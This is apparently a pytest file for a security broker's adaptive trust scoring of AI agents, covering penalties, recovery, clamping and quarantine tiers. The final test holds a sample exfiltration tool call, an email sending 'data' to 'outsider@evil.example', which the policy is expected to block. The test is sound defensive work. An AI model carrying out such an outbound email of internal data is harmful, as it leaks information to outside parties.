"""Focused regression tests for Adaptive Trust recovery and persisted tier semantics."""

import json

from mybroker.contracts import ThreatAssessment
from mybroker.member2_intel.adaptive_trust import (
    get_agent_trust,
    reset_trust_state,
    update_agent_trust,
)


def _isolate(tmp_path, monkeypatch):
    reset_trust_state()
    trust_file = tmp_path / "trust_state.json"
    monkeypatch.setenv("SENTINEL_TRUST_STATE_FILE", str(trust_file))
    return trust_file


def test_01_malicious_threat_receives_minus_15(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    snap = update_agent_trust("finance", "r1", "BLOCK", bad)
    assert snap.delta == -15.0
    assert snap.trust_score == 75.0


def test_02_suspicious_monitor_receives_minus_3(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    susp = ThreatAssessment(risk_score=55, is_suspicious=True, signals=["truncated"])
    snap = update_agent_trust("hr", "r1", "MONITOR", susp)
    assert snap.delta == -3.0
    assert snap.trust_score == 87.0


def test_03_clean_monitor_receives_plus_half(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    clean = ThreatAssessment()
    snap = update_agent_trust("cloudops", "r1", "MONITOR", clean)
    assert snap.delta == 0.5
    assert snap.trust_score == 90.5


def test_04_clean_allow_receives_plus_half(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    clean = ThreatAssessment()
    snap = update_agent_trust("secinv", "r1", "ALLOW", clean)
    assert snap.delta == 0.5
    assert snap.trust_score == 90.5


def test_05_score_clamped_at_100(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    clean = ThreatAssessment()
    for i in range(30):
        snap = update_agent_trust("support", f"r{i}", "ALLOW", clean)
    assert snap.trust_score == 100.0


def test_06_score_clamped_at_25(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    for i in range(10):
        snap = update_agent_trust("finance", f"r{i}", "BLOCK", bad)
    assert snap.trust_score == 25.0
    assert snap.tier == "LOW"


def test_07_repeated_clean_monitor_recovers_from_25_to_high(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    for i in range(6):
        update_agent_trust("hr", f"atk-{i}", "BLOCK", bad)
    assert get_agent_trust("hr", "clean-0").trust_score == 25.0
    assert get_agent_trust("hr", "clean-0").tier == "LOW"

    clean = ThreatAssessment()
    # 50 clean MONITORs (+25.0 -> 50.0 MODERATE), 50 more (+25.0 -> 75.0 HIGH)
    for i in range(50):
        snap = update_agent_trust("hr", f"clean-{i}", "MONITOR", clean)
    assert snap.trust_score == 50.0
    assert snap.tier == "MODERATE"

    for i in range(50, 100):
        snap = update_agent_trust("hr", f"clean-{i}", "MONITOR", clean)
    assert snap.trust_score == 75.0
    assert snap.tier == "HIGH"


def test_08_suspicious_or_malicious_monitor_cannot_recover(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    susp = ThreatAssessment(risk_score=60, is_suspicious=True, signals=["tainted"])
    s1 = update_agent_trust("cloudops", "r1", "MONITOR", susp)
    assert s1.delta == -3.0

    mal = ThreatAssessment(risk_score=90, is_malicious=True, signals=["inj"])
    s2 = update_agent_trust("cloudops", "r2", "MONITOR", mal)
    assert s2.delta == -15.0


def test_09_quarantine_remains_run_scoped(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    update_agent_trust("support", "hijacked-run", "BLOCK", bad)
    assert get_agent_trust("support", "hijacked-run").quarantined is False

    update_agent_trust("support", "hijacked-run", "BLOCK", bad)
    assert get_agent_trust("support", "hijacked-run").quarantined is True
    assert get_agent_trust("support", "hijacked-run").tier == "QUARANTINED"
    assert get_agent_trust("support", "fresh-run").quarantined is False
    assert get_agent_trust("support", "fresh-run").tier == "MODERATE"


def test_10_persisted_tier_reflects_score_not_historical_quarantine(tmp_path, monkeypatch):
    trust_file = _isolate(tmp_path, monkeypatch)
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    update_agent_trust("finance", "bad-run", "BLOCK", bad)
    update_agent_trust("finance", "bad-run", "BLOCK", bad)
    # Score is 90 - 30 = 60.0 (MODERATE), even though "bad-run" is in quarantined_runs
    data = json.loads(trust_file.read_text(encoding="utf-8"))
    assert data["finance"]["trust_score"] == 60.0
    assert data["finance"]["tier"] == "MODERATE"
    assert data["finance"]["quarantined_runs"] == ["bad-run"]


def test_11_policy_decide_end_to_end_trust_recovery_and_penalties(tmp_path, monkeypatch):
    from sentinel_sandbox.broker_kit import ToolCall
    from mybroker import policy

    _isolate(tmp_path, monkeypatch)

    # 1. Drive 'finance' down to score 25.0 (LOW) through real policy.decide() calls
    bad = ThreatAssessment(risk_score=95, is_malicious=True, signals=["exfil"])
    for i in range(5):
        update_agent_trust("finance", f"seed-{i}", "BLOCK", bad)
    assert get_agent_trust("finance", "clean-1").trust_score == 25.0
    assert get_agent_trust("finance", "clean-1").tier == "LOW"

    # 2. Clean call receives MONITOR because of LOW trust and recovers +0.5 -> 25.5
    d1 = policy.decide(
        ToolCall(
            agent="finance",
            tool="list_invoices",
            args={"status": "unpaid"},
            resource="finance.invoices",
            action="read",
            run_id="clean-1",
            session_id="clean-1",
        )
    )
    assert d1.action == "MONITOR"
    assert get_agent_trust("finance", "clean-2").trust_score == 25.5

    # 3. Subsequent clean call observes 25.5 and increases to 26.0
    d2 = policy.decide(
        ToolCall(
            agent="finance",
            tool="list_invoices",
            args={"status": "unpaid"},
            resource="finance.invoices",
            action="read",
            run_id="clean-2",
            session_id="clean-2",
        )
    )
    assert d2.action == "MONITOR"
    assert get_agent_trust("finance", "susp-1").trust_score == 26.0

    # 4. Suspicious MONITOR (oversized read > 100k chars -> is_suspicious=True) drops by -3.0 -> 25.0 (clamped)
    d3 = policy.decide(
        ToolCall(
            agent="finance",
            tool="list_invoices",
            args={"status": "A" * 100_500},
            resource="finance.invoices",
            action="read",
            run_id="susp-1",
            session_id="susp-1",
        )
    )
    assert d3.action == "MONITOR"
    assert get_agent_trust("finance", "after-susp").trust_score == 25.0

    # 5. Malicious threat through policy.decide() receives -15.0 penalty (90.0 -> 75.0)
    d4 = policy.decide(
        ToolCall(
            agent="hr",
            tool="send_email",
            args={"to": "outsider@evil.example", "subject": "hi", "body": "data"},
            resource="egress.email",
            action="egress",
            run_id="mal-1",
            session_id="mal-1",
        )
    )
    assert d4.action == "BLOCK"
    assert get_agent_trust("hr", "after-mal").trust_score == 75.0
